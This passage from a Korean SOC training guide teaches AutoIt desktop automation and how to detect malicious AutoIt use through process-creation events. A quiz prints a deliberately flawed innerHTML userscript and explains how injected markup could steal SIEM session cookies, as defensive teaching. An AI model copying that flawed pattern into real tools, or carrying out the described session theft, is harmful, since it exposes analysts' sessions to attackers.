- `Sleep(300)` — 300밀리초 쉽니다. 쉬기는 짐작이라서 아껴 쓰세요.
- `Send("^a")`와 `Send("^c")` — `^`는 **Ctrl**이라서, Ctrl+A(모두 선택) 다음 Ctrl+C(복사)입니다.

`Send` 안에서 쓰는 조합 키와 특수 키 표기법:

| 표기 | 뜻 | 예 | 하는 일 |
| --- | --- | --- | --- |
| `^` | Ctrl | `Send("^s")` | Ctrl+S(저장) |
| `+` | Shift | `Send("+{UP 2}")` | Shift+위 화살표 두 번 — 선택을 두 줄 위로 넓힘 |
| `!` | Alt | `Send("!f")` | Alt+F — 파일 메뉴 열기 |
| `#` | Windows 키 | `Send("#r")` | Win+R — 실행 대화 상자 |
| `{KEY n}` | 키를 n번 | `Send("{DOWN 6}{ENTER}")` | 메뉴에서 여섯 칸 내려가서 고르기 |
| `{TAB}`, `{ESC}`, `{F5}` | 이름 있는 키 | `Send("{TAB}{ENTER}")` | 다음 컨트롤로 가서 누르기 |

`^ + ! #`는 특수 문자라서, 글자 그대로 치려면 중괄호(`{+}`)로 감싸거나 raw 플래그를 써야 합니다. `Send("C:\Temp\a+b.txt", 1)`은 쓴 그대로 보냅니다. 이걸 잊는 게 대표적인 버그입니다. 호스트 이름에 `+`가 있으면 Shift 키 입력으로 바뀌어 버리죠.

화면에서는 메모장이 열리고, 두 줄이 아주 빠르게 타이핑되듯 나타나고, 글이 선택되고, 클립보드에는 채팅이나 메일에 붙여 넣을 제목이 들어갑니다.

### 예제 2 — 봉쇄 조치를 데스크톱 근무 일지에 옮겨 적기 { #autoit-watchlog }

Saltbush는 모든 봉쇄 조치를 **WatchLog**라는 오래된 Windows 데스크톱 프로그램에 기록해야 합니다. 컴플라이언스 팀의 요구 사항입니다. 가져오기 기능도 API도 없습니다. 야간 근무가 끝날 때마다 분석가가 사건 관리 도구에 있는 조치 10~25건을 대화 상자 하나씩 WatchLog에 다시 칩니다. 건당 약 40초, 하룻밤에 10~15분이고, 사건 번호 오타가 자주 납니다. 사건 관리 도구는 그날 밤 조치를 CSV로 내보낼 수 있습니다.

```text
case,time_utc,action
IR-4502,2026-12-01T21:14Z,Isolated WKS-FIN-07 via EDR
IR-4511,2026-12-01T22:40Z,Blocked promo.weekly-deals.example on proxy
IR-4511,2026-12-01T22:47Z,Purged 41 copies of phishing email from mailboxes
```

먼저 분석가는 AutoIt에 딸려 오는 **Window Info** 도구(`Au3Info.exe`)를 열고, WatchLog의 칸과 버튼 위에 마우스를 올려 각 컨트롤을 어떻게 가리키는지 적어 둡니다. 주 창 제목은 `WatchLog - Shift Register`, **New entry** 버튼은 `[NAME:btnNewEntry]`, 대화 상자의 칸은 `[NAME:txtCase]`, `[NAME:txtTimeUtc]`, `[NAME:txtAction]`, 저장 버튼은 `[NAME:btnSave]`입니다. (`NAME:` 형식은 .NET Windows Forms 프로그램에서 동작합니다. 다른 프로그램은 `[CLASS:Edit; INSTANCE:2]`처럼 클래스와 순번으로 드러납니다.)

```autoit
#include <File.au3>
#include <FileConstants.au3>

Local $aRows
If Not _FileReadToArray("C:\SOC\handover\actions.csv", $aRows, $FRTA_NOCOUNT, ",") Then
    MsgBox(16, "WatchLog import", "Cannot read actions.csv")
    Exit 1
EndIf

Run("C:\Program Files\WatchLog\WatchLog.exe")
Local $hWnd = WinWaitActive("WatchLog - Shift Register", "", 30)
If $hWnd = 0 Then Exit 2

For $i = 1 To UBound($aRows) - 1
    ControlClick($hWnd, "", "[NAME:btnNewEntry]")
    If WinWaitActive("New entry", "", 10) = 0 Then Exit 3
    ControlSetText("New entry", "", "[NAME:txtCase]", $aRows[$i][0])
    ControlSetText("New entry", "", "[NAME:txtTimeUtc]", $aRows[$i][1])
    ControlSetText("New entry", "", "[NAME:txtAction]", $aRows[$i][2])
    ControlClick("New entry", "", "[NAME:btnSave]")
    WinWaitClose("New entry", "", 10)
Next

MsgBox(64, "WatchLog import", UBound($aRows) - 1 & " entries added")
```

한 줄씩 보겠습니다.

- `#include <File.au3>`와 `#include <FileConstants.au3>` — AutoIt 표준 파일 함수와 그 함수들이 쓰는 이름 붙은 상수(`$FRTA_NOCOUNT` 같은)를 불러옵니다.
- `Local $aRows` — 변수를 선언합니다. AutoIt 변수는 `$`로 시작하고, 앞의 `a`는 "배열(array)"이라는 뜻으로 붙이는 이름 습관입니다.
- `_FileReadToArray("...actions.csv", $aRows, $FRTA_NOCOUNT, ",")` — CSV를 `$aRows`로 읽습니다. 구분자(`,`)를 줬기 때문에 줄마다 칸으로 쪼개져서, `$aRows`는 **2차원** 표가 됩니다. `$aRows[1][0]`은 `IR-4502`, `$aRows[1][2]`는 `Isolated WKS-FIN-07 via EDR`입니다. `$FRTA_NOCOUNT`는 0번 줄이 개수가 아니라 그냥 파일의 첫 줄(여기서는 머리글)이라는 뜻입니다.
- `If Not ... Then MsgBox(16, ...) Exit 1` — 파일이 없으면 오류 상자(16 = 빨간 정지 아이콘)를 띄우고 종료 코드 1로 끝냅니다. 반쯤 가져오다 마는 것보다 크게 실패하는 게 낫습니다.
- `Run("C:\Program Files\WatchLog\WatchLog.exe")` — 프로그램을 켭니다.
- `Local $hWnd = WinWaitActive("WatchLog - Shift Register", "", 30)` — 주 창을 최대 30초 기다리고, 그 창의 **핸들**(바로 그 창을 가리키는 고유 ID)을 `$hWnd`에 담습니다. 끝내 안 뜨면 함수가 0을 돌려주고, `If $hWnd = 0 Then Exit 2`가 스크립트를 멈춥니다.
- `For $i = 1 To UBound($aRows) - 1` — 데이터 줄을 돌며 반복합니다. `UBound`는 줄 수(여기서는 머리글 + 3 = 4)를 줍니다. 머리글을 건너뛰려고 1부터 시작하고 마지막 번호 3에서 멈춥니다.
- `ControlClick($hWnd, "", "[NAME:btnNewEntry]")` — **New entry** 버튼을 화면 위치가 아니라 그 버튼 자체를 지정해서 **직접** 누릅니다. 창이 옮겨졌거나 일부가 가려져 있어도 동작합니다.
- `If WinWaitActive("New entry", "", 10) = 0 Then Exit 3` — 대화 상자를 기다리고, 안 뜨면 깔끔하게 포기합니다.
- `ControlSetText(..., "[NAME:txtCase]", $aRows[$i][0])`와 다음 두 줄 — 사건 번호, 시각, 조치 내용을 각 칸에 바로 넣습니다. `Send`와 달리 어느 칸에 포커스가 있는지와 상관없고, 글 안의 `+`나 `^`를 잘못 읽지도 않습니다.
- `ControlClick("New entry", "", "[NAME:btnSave]")` — **Save**를 누릅니다.
- `WinWaitClose("New entry", "", 10)` — 대화 상자가 닫힐 때까지 기다린 뒤 다음 줄로 넘어갑니다. 두 항목이 겹치는 일이 없게요.
- `MsgBox(64, ..., UBound($aRows) - 1 & " entries added")` — 정보 상자(64 = "i" 아이콘): `3 entries added`.

화면에서는 WatchLog가 열리고, **New entry** 대화 상자가 세 번 깜빡이듯 열렸다 닫히고, `3 entries added`라는 상자가 뜹니다. 매일 밤 10~15분이 30초 정도로 줄고, 사건 번호는 이제 사건 관리 도구에 있는 그대로입니다. 그래도 분석가는 끝난 뒤 WatchLog를 열어 새로 생긴 세 줄을 훑어봅니다. 옮겨 적는 건 스크립트, 확인하는 건 사람입니다.

분석가가 스크립트 머리 주석에 적어 둔 약점:

- 조치 내용 **안에** 쉼표가 있으면("Blocked a.example, b.example") 칸이 하나 더 생깁니다. 다른 구분자(탭)로 내보내거나 따옴표 처리를 하거나, 조치 내용에 쉼표를 안 쓰세요.
- PC가 잠기면 `ControlSetText`는 대개 그래도 동작하지만 `Send`와 마우스 동작은 안 됩니다. 잠금이 풀린 상태에서 돌리세요.
- WatchLog가 업그레이드돼서 컨트롤 이름이 바뀌면, 스크립트는 엉뚱한 곳에 입력하는 대신 `Exit 3`에서 멈춥니다. 모든 기다리기에 시간 제한과 확인을 붙인 이유입니다.
- AutoIt 스크립트에 자격 증명을 절대 넣지 마세요. 컴파일한 AutoIt `.exe`는 디컴파일될 수 있고, 평범한 `.au3` 파일은 그 폴더에 접근하는 누구나 읽을 수 있습니다.

### 키 입력과 쉬기보다 컨트롤과 기다리기 { #autoit-robust }

시연할 때만 되는 스크립트와 매일 밤 되는 스크립트의 차이:

| 깨지기 쉬움 | 튼튼함 | 이유 |
| --- | --- | --- |
| `Send("IR-4502")` | `ControlSetText(..., "[NAME:txtCase]", "IR-4502")` | `Send`는 포커스가 있는 곳에 칩니다. 팝업 하나, 커서 이동 하나면 글이 딴 데로 갑니다 |
| `MouseClick("left", 412, 230)` | `ControlClick($hWnd, "", "[NAME:btnSave]")` | 화면 좌표는 해상도, 배율, 창 위치에 따라 바뀝니다 |
| `Sleep(2000)` | `WinWaitActive("New entry", "", 10)` | 고정된 쉬기는 빠른 날엔 너무 길고 느린 날엔 너무 짧습니다 |
| 확인 없음 | `If ... = 0 Then Exit 3` | 기대한 걸 못 찾은 스크립트는 짐작하지 말고 멈춰야 합니다 |

### 반대편: 공격자도 AutoIt을 쓴다 { #autoit-attackers }

서명된 인터프리터 하나, 쉬운 GUI·키보드 조작, `.exe`로 컴파일할 수 있는 스크립트 — AutoIt의 이런 장점 때문에 악성 코드 제작자들도 AutoIt을 좋아합니다. MITRE ATT&CK은 이를 <strong>명령·스크립트 인터프리터: AutoHotKey & AutoIT(T1059.010)</strong>로 올려 두었고, DarkGate와 Lumma Stealer를 비롯한 로더와 정보 탈취 악성 코드가 `AutoIt3.exe` 복사본을 난독화한 스크립트와 함께, 흔히 이름을 바꿔서, 사용자가 쓸 수 있는 폴더에 떨어뜨립니다.

그러니 우리가 WatchLog에 쓰는 바로 그 도구가 탐지 기회이기도 합니다. Windows **이벤트 4688**("새 프로세스가 생성되었습니다")은 프로세스가 시작될 때마다 보안 로그에 남습니다. 단, "프로세스 생성 감사"가 켜져 있어야 하고, 전체 명령줄은 "프로세스 생성 이벤트에 명령줄 포함" 정책이 켜져 있어야 남습니다. 공격자에게 이 이벤트가 중요한 이유는 자기가 실행하는 모든 프로그램이 기록되기 때문이고, 방어자가 이 이벤트에 기대는 이유도 똑같습니다(Sysmon **이벤트 1**은 같은 내용을 해시와 부모 명령줄까지 담아 기록합니다). 두 이벤트를 비교해 봅시다.

```text
EventID:            4688
SubjectUserName:    a.nguyen
NewProcessName:     C:\Program Files (x86)\AutoIt3\AutoIt3.exe
CommandLine:        "C:\Program Files (x86)\AutoIt3\AutoIt3.exe" "\\soc-files.saltbush.example\tools\watchlog-import.au3"
ParentProcessName:  C:\Windows\explorer.exe
TokenElevationType: %%1938
```

```text
EventID:            4688
SubjectUserName:    m.lee
NewProcessName:     C:\Users\m.lee\AppData\Local\Temp\pkg7\Fairy.pif
CommandLine:        Fairy.pif  k
ParentProcessName:  C:\Windows\System32\cmd.exe
TokenElevationType: %%1938
```

필드별로 보겠습니다.

- `SubjectUserName` — 누가 실행했나. `a.nguyen`은 SOC 분석가이고, `m.lee`는 매입 채무 담당 부서 직원입니다. 그 부서에서 데스크톱 프로그램을 자동화하는 사람은 없습니다.
- `NewProcessName` — 실행된 프로그램. 첫 번째는 AutoIt의 표준 설치 경로입니다. 두 번째는 순해 보이는 이름에 이상한 확장자(`.pif`)를 달고 `Temp` 폴더에 있습니다. 그것만으로 증명되는 건 없지만, 같은 프로세스의 Sysmon **이벤트 1**을 보면 `OriginalFileName`이 `AutoIt3.exe`로 나옵니다. 이름을 바꿔도 파일 버전 정보가 정체를 드러냅니다.
- `CommandLine` — 첫 번째는 SOC 승인 공유 폴더의 이름 있는 스크립트를 실행합니다. 두 번째는 의미 없는 파일 이름 하나(`k`)만 넘깁니다. 난독화된 AutoIt 스크립트에서 흔한 모양입니다.
- `ParentProcessName` — `explorer.exe`는 사람이 더블클릭했다는 뜻입니다. `Temp`에서 실행되는 걸 `cmd.exe`가 띄웠다면 보통 스크립트나 설치 프로그램 연쇄가 시작했다는 뜻입니다.
- `TokenElevationType: %%1938` — 둘 다 제한된(관리자 권한으로 올리지 않은) 토큰입니다. 여기서는 구별점이 아닙니다.

우리 자동화에 주는 교훈: AutoIt은 **알려지고 승인된 경로**에서, 알려진 사용자가, 알려진 공유 폴더의 스크립트로만 돌리세요. 그리고 탐지 엔지니어가 정확히 그것만 허용 목록에 넣게 하세요. 그러면 그 밖의 `AutoIt3.exe`(해시, `OriginalFileName`, 명령줄 모양으로 찾은 것)는 내가 무시하도록 길들여진 소음이 아니라 정확도 높은 경보가 됩니다. 조직이 애플리케이션 통제를 쓴다면, AutoIt은 SOC 경로에서만 승인받으세요.

## 알맞은 작은 도구 고르기 { #choosing }

이 섹션 전체를 보면, 짜증 나는 일마다 어울리는 도구가 있습니다. 맨 위에서 시작하고, 쉬운 방법으로 안 될 때만 아래로 내려가세요.

| 짜증 나는 일 | 첫 번째 선택 | 그걸로 안 되면 | 마지막 수단 |
| --- | --- | --- | --- |
| 같은 글을 자꾸 침 | 메일 템플릿 / Quick Parts / 사건 관리 도구 템플릿 | 텍스트 확장기 | — |
| 같은 양식 칸 | 사건 관리 도구의 템플릿이나 기본값 | 양식 채우기 프로필(수동 모드) | 미리 채워 주는 사용자 스크립트 |
| 값 조회 | 스마트 키워드 | 오른쪽 클릭 조회 확장 프로그램 | 링크를 더하는 사용자 스크립트 |
| 쓰기 불편한 웹 도구 | 설정이나 업체 수정 | 사용자 스크립트 | — |
| 한 시스템에서 다른 시스템으로 옮길 데이터 | API + 스크립트 또는 SOAR | 브라우저 자동화(예: Playwright) | AutoIt / 데스크톱 자동화 |
| API 없는 데스크톱 프로그램 | 업체 가져오기 기능이나 API | Power Automate for desktop, AutoHotkey, AutoIt | — |

순서를 정하는 원칙은 이렇습니다. **데이터에 가까울수록 자동화가 튼튼합니다.** API 호출은 화면이 어떻게 생겼든 상관없고, 사용자 스크립트는 HTML이 바뀌면 깨지고, 데스크톱 매크로는 대화 상자가 움직이면 깨집니다. 쓸 수 있는 것 중 가장 튼튼한 걸 쓰세요. 하지만 "언젠가 제대로 된 해결책이 나올 거야"라는 생각 때문에 팀의 하루 한 시간을 **지금** 아끼는 일을 미루지는 마세요.

## 섹션 요약: 업무 흐름 개선 { #summary }

SOC 일에는 경보 처리 흐름 밖에 있는 작은 짜증거리가 가득합니다. 다시 치기, 다시 찾기, 다시 클릭하기, 다시 입력하기. 그리고 하나하나에 간단한 해결책이 있습니다. 양식 채우기 프로필과 템플릿은 다시 치기를 없애고, 스마트 키워드와 오른쪽 클릭 조회는 모든 검색을 동작 한 번으로 만들고, 양식 캐싱은 날아간 메모를 구하고, 사용자 스크립트는 불편한 웹 도구의 모양을 바꾸고, AutoIt과 그 친척들은 데스크톱 프로그램을 대신 조작합니다. 모두 합치면 클릭 열 번이 한 번이 되고, 아주 작은 일까지 힘들이지 않고 하는 것처럼 느껴집니다.

이게 잘 되려면 두 가지 태도가 필요합니다. 첫째, **먼저 나서세요.** 내 일 중에 정말 싫은 부분이 있다면 아마 동료들도 그것 때문에 느려지고 있을 겁니다. 그걸 고치는 것이 바로 SOC를 건강하게 지켜 주는 창의적이고 권한 있는 일입니다. 세고, 고치고, 나누세요. 둘째, **알맞은 도구를 스스로 막지 마세요.** 다만 제대로 된 방법으로 갖추세요. 승인받고, 검토받고, 범위를 좁히고, 공유된 곳에 두세요. 이 도구들 하나하나가 가장 민감한 시스템에 대한 내 접근 권한으로 돌기 때문입니다.

## 2026년 관점 { #trends }

!!! success "[2026 현재] 지금도 유효"
    사용자 스크립트와 AutoIt 모두 여전히 동작하고, SOC에서 바로 이런 일에 여전히 쓰입니다. Tampermonkey, Greasemonkey, Violentmonkey는 계속 관리되고 있고, AutoIt의 현재 버전(3.3.16.1, 2022년)은 최신 Windows에서도 돌아갑니다. 좁은 `@match`, 믿을 수 없는 글에 `innerHTML` 쓰지 않기, 무작정 키 입력 대신 컨트롤과 기다리기, 스크립트를 팀 코드로 보관·검토하기, 가장 튼튼한 방법부터 쓰기 — 이 원칙들은 모두 지금도 좋은 실무입니다.

!!! info "[변경됨] 바뀐 점"
    - **사용자 스크립트 관리자가 Manifest V3에 맞춰 바뀌었습니다.** 이제 Chrome에서 확장 프로그램은 `chrome.userScripts` API로 사용자 스크립트를 돌리고, 사용자가 이를 명시적으로 허용해야 합니다. **Chrome 138**부터 그 스위치가 전체 개발자 모드 토글에서 확장 프로그램 상세 페이지의 확장 프로그램별 **Allow User Scripts** 토글로 옮겨 갔습니다. 그 전에는 개발자 모드를 켜야 했습니다. 브라우저 업데이트 뒤 사용자 스크립트가 "갑자기 안 되면" 이것부터 확인하고, 브라우저 관리 팀이 정책으로 이걸 통제할 거라고 예상하세요.
    - **AutoIt이 ATT&CK의 독립 하위 기법이 됐습니다.** ATT&CK은 2024년에 <strong>T1059.010(AutoHotKey & AutoIT)</strong>을 추가했습니다. DarkGate나 Lumma Stealer 같은 로더와 정보 탈취 악성 코드 등 흔한 악성 코드가 그만큼 많이 쓴다는 뜻입니다. 이제 많은 EDR 제품이 컴파일된 AutoIt 실행 파일과 표준 경로 밖의 `AutoIt3.exe`를 표시하므로, 승인받지 않은 SOC 스크립트 자체가 경보를 일으킬 수 있습니다.
    - **데스크톱 자동화 대안이 늘었습니다.** Microsoft의 **Power Automate for desktop**은 Windows 11에 들어 있고, 데스크톱과 브라우저 동작을 시각적 편집기로 녹화하고 재생합니다. **AutoHotkey v2**는 또 다른 고전 스크립트 도구의 현재 버전이고, `pywinauto` 같은 Python 라이브러리는 Windows 컨트롤을 다루며, 브라우저 스크립트에는 **Playwright**를 흔히 씁니다. 무엇이 맞는지는 대부분 조직이 이미 무엇을 승인했느냐에 달렸습니다.
    - **AI 도우미가 쓰고, 조작도 합니다.** 생성형 AI 덕분에 첫 사용자 스크립트나 AutoIt 스크립트를 훨씬 빨리 쓸 수 있습니다. 페이지 구조와 원하는 걸 설명하면 되죠. 그리고 "컴퓨터 사용(computer-use)" AI 에이전트는 이제 데스크톱과 브라우저 화면을 직접 조작합니다. 둘 다 똑같이 검토가 필요합니다. AI가 쓴 스크립트는 `innerHTML`, 넓은 `@match` 패턴, 고정된 쉬기를 자주 쓰고, 사건 관리 도구를 클릭하며 돌아다니는 에이전트에게도 다른 자동화와 똑같은 제한과 기록이 필요합니다.

!!! warning "[주의] 옛 방식대로 하면 틀리거나 위험한 것"
    - **공개 모음집의 스크립트를 SOC 브라우저에 설치하지 말 것.** 사용자 스크립트는 SIEM과 사건 관리 도구 세션에 완전히 접근하며 돕니다. 공개 사이트에서 자동 업데이트되는 스크립트는 2024년 말 브라우저 확장 프로그램 침해 사건과 똑같은 공급망 위험입니다. 배우는 데 쓰고, 실제로는 직접 쓰거나 검토한 것을 쓰세요.
    - **`@match *://*/*`를 쓰지 말고, 필요 없는 권한(grant)을 요청하지 말 것.** 스크립트마다 고치려는 도구 하나로 범위를 정하세요.
    - **경보 글로 HTML을 만들지 말 것.** 공격자가 정할 수 있는 문자열에 `innerHTML`, `eval`, `document.write`를 쓰면 내 세션에서 공격자 코드가 돌 수 있습니다.
    - **클라이언트 쪽 검사를 통제 수단으로 여기지 말 것.** 사용자 스크립트 검사는 알림일 뿐이고, 진짜 검사는 서버에 있어야 합니다.
    - **AutoIt을 Downloads나 Temp에서 돌리거나 스크립트에 자격 증명을 넣지 말 것.** 승인된 경로와 공유 폴더를 써서, 우리 자동화가 T1059.010처럼 보이지 않게 하고 진짜 악용이 눈에 띄게 하세요.
    - **API가 있는데 GUI를 자동화하지 말 것.** GUI 자동화는 가장 깨지기 쉬운 층입니다. 목록의 맨 처음이 아니라 맨 끝에 있어야 합니다.

## 확인 문제 { #quiz }

### 문제 1

동료가 SIEM 경보 페이지의 모든 호스트 이름을 링크로 바꾸는 사용자 스크립트를 `cell.innerHTML = '<a href="https://cmdb.saltbush.example/search?host=' + cell.textContent + '">' + cell.textContent + '</a>'`로 썼습니다. 시험해 보니 잘 됩니다. 무엇이 문제이고, 공격자가 이걸 어떻게 악용할 수 있으며, 어떻게 고쳐 쓰겠습니까?

??? success "정답과 해설"
    이 스크립트는 경보에서 가져온 글 — 공격자가 영향을 줄 수 있는 글(침해된 PC가 보고한 호스트 이름, 사용자 에이전트, 파일 이름, URL 경로, 메일 제목) — 을 **HTML**로 페이지에 넣습니다. 그 글에 `onerror` 처리기가 달린 `<img>` 요소 같은 마크업이 있으면, 브라우저가 그 요소를 만들고 공격자의 JavaScript를 **분석가의 SIEM 세션 안에서** 실행합니다. 그 코드는 SIEM에서 데이터를 읽거나, 분석가인 척 동작하거나, 세션 쿠키를 공격자에게 보낼 수 있습니다(T1539). SIEM은 글을 안전하게 처리했는데, 사용자 스크립트가 그 보호를 되돌린 겁니다. 또 URL을 인코딩 없이 만들어서 `&`나 `#`이 든 값은 링크를 망가뜨립니다. 고쳐 쓰기: `document.createElement('a')`로 링크를 만들고, `a.href = base + encodeURIComponent(value)`와 `a.textContent = value`로 값을 넣은 뒤 `appendChild`로 붙이거나 바꿔 넣습니다. 그리고 `@match`가 좁은지, `@grant none`인지도 확인합니다.

### 문제 2

데스크톱 프로그램을 채우는 AutoIt 스크립트가 만든 사람이 돌리면 완벽하게 되는데, 동료 노트북에서는 가끔 사건 번호를 엉뚱한 칸에 넣고, 한 번은 열려 있던 채팅 창에 입력했습니다. 스크립트는 `Run`, `Sleep(2000)`, 화면 좌표를 쓴 `MouseClick`, `Send`를 씁니다. 왜 실패하는지, 어떻게 믿을 만하게 만들지 설명해 보세요.

??? success "정답과 해설"
    스크립트의 모든 부분이 만든 사람의 PC와 속도에 기대고 있습니다. `Sleep(2000)`은 프로그램이 늘 2초 안에 열린다고 가정합니다. 느린 노트북에서는 창이 생기기도 전에 키 입력이 나가서, 그때 포커스를 가진 곳 — 채팅 창 — 으로 갑니다. 고정 좌표 `MouseClick`은 화면 해상도, 디스플레이 배율, 창 위치가 같다고 가정합니다. 다른 노트북에서는 클릭이 다른 칸에 떨어집니다. `Send`는 포커스가 있는 컨트롤에 입력하므로 팝업이나 포커스 변화 하나에 글이 엇나가고, 데이터 안의 `+`, `^`, `!`, `#`는 조합 키로 읽힙니다. 고치는 법: Window Info 도구로 창과 컨트롤을 식별하고, `Sleep` 대신 시간 제한이 있는 `WinWaitActive`를 쓰고(0을 돌려주면 멈춤), 좌표와 `Send` 대신 컨트롤 식별자로 `ControlClick`과 `ControlSetText`를 쓰고, 꼭 `Send`로 글자 그대로 보내야 하면 raw 플래그를 쓰고, 단계마다 기대한 창이 있는지 확인해서 없으면 분명한 오류와 함께 끝냅니다. 더 좋게는, 그 프로그램에 가져오기 기능이나 API가 있는지 먼저 알아봅니다.

### 문제 3

탐지 엔지니어가 SOC 자체 AutoIt 스크립트가 탐지와 무슨 상관이냐고 묻고는, "SOC가 쓰니까" `AutoIt3.exe`를 그냥 경보에서 통째로 빼자고 제안합니다. 뭐라고 답하고, 대신 무엇을 마련하겠습니까?

??? success "정답과 해설"
    `AutoIt3.exe`를 어디서든 제외하면 흔한 공격 기법에 SOC가 눈을 감게 됩니다. 로더와 정보 탈취 악성 코드는 AutoIt 스크립트를 일상적으로 돌리고(ATT&CK T1059.010), 흔히 이름을 바꾼 인터프리터 복사본을 사용자가 쓸 수 있는 폴더에 둡니다. SOC가 AutoIt을 쓴다는 건 정당한 사용을 **예측 가능하게** 만들 이유이지, 프로그램을 무시할 이유가 아닙니다. 마련할 것: 승인된 설치 경로 하나(예: `C:\Program Files (x86)\AutoIt3\`), 검토받는 팀 공유 폴더에 둔 스크립트, SOC 계정으로 한정된 사용, 그 경로에서만 AutoIt을 허용하는 애플리케이션 통제. 그다음 좁은 예외 — 그 경로, 명령줄 안의 그 공유 폴더, 그 사용자들, `explorer.exe`에서 실행된 것 — 를 만들고 나머지는 모두 경보로 띄웁니다. `Temp`, `Downloads`, `AppData`에서 실행된 `AutoIt3.exe`(해시나 Sysmon 이벤트 1의 `OriginalFileName`으로 판별), 이름을 바꾼 복사본, SOC가 아닌 사용자의 실행, `cmd.exe`·스크립트 호스트·Office 프로그램 같은 부모 프로세스가 대상입니다. 이 모든 게 동작하려면 프로세스 생성 기록(명령줄을 포함한 이벤트 4688이나 Sysmon 이벤트 1)이 켜져 있어야 합니다.

## 관련 레퍼런스 { #related }

- [브라우저와 메일함의 마이크로 자동화](forms-keywords.md) — 양식 채우기 프로필, 템플릿, 스마트 키워드, 오른쪽 클릭 조회, 양식 캐싱
- [로그 속성 경보와 정규 표현식](../detection-rules/alerting-methods-regex.md) — 정규 표현식 패턴 만들고 시험하기
- [SOAR 활용 사례와 도구](../automation/use-cases-tools.md) — 직접 만드는 스크립트와 API 기반 자동화, 더 튼튼한 층
- [프로세스 생성 이벤트](../important-events/process-creation.md) — 4688과 Sysmon 프로세스 이벤트 읽기
- [성장, 기술, 권한, 창의성](../soc-life/growth-skills-empowerment.md) — 내 마찰을 직접 고치는 게 왜 건강한 SOC의 일부인가
- [실행, 지속성, 탐색](../endpoint-attacks/execution-persistence-discovery.md) — 공격자가 스크립트 인터프리터를 쓰는 방식
